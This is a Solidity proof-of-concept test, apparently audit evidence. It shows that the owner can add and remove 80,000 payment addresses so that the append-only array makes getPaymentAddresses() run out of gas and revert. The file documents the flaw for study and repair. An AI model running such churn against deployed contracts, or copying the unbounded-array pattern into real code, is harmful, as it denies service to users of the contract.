// SPDX-License-Identifier: UNLICENSED
pragma solidity ^0.8.26;
import "./ExhibitHarness.sol";

contract Exploit_9007_L01_r4 is ExhibitHarness {
    function exploit() internal override {
        _impact("token_decimals", 18);
        _impact("cond_admin_action", 1);
        _impact("broken_invariant", 1);

        // Before churn: empty array, enumeration succeeds with a 10M gas budget.
        (bool okBefore, ) = address(blueprint).staticcall{gas: 10_000_000}(
            abi.encodeWithSignature("getPaymentAddresses()")
        );
        assertTrue(okBefore, "getPaymentAddresses should succeed before churn");

        // Owner churn: add then remove distinct addresses. removePaymentAddress
        // only flips paymentAddressEnableMp and never shrinks the append-only array.
        uint256 n = 80000;
        for (uint256 i = 0; i < n; i++) {
            blueprint.addPaymentAddress(address(uint160(0x10000 + i)));
        }
        for (uint256 i = 0; i < n; i++) {
            blueprint.removePaymentAddress(address(uint160(0x10000 + i)));
        }

        // After churn: 80000 retained (disabled) entries make enumeration exceed
        // the same gas budget, so the view call reverts.
        (bool okAfter, ) = address(blueprint).staticcall{gas: 10_000_000}(
            abi.encodeWithSignature("getPaymentAddresses()")
        );
        assertFalse(okAfter, "getPaymentAddresses should fail after churn");

        // Array grew monotonically; removed entries are retained but disabled.
        address[] memory list = blueprint.getPaymentAddresses();
        assertEq(list.length, n, "array should retain all entries");
        assertEq(list[0], address(uint160(0x10000)), "first entry retained");
        assertFalse(
            blueprint.paymentAddressEnableMp(address(uint160(0x10000))),
            "removed entry should be disabled"
        );
    }
}
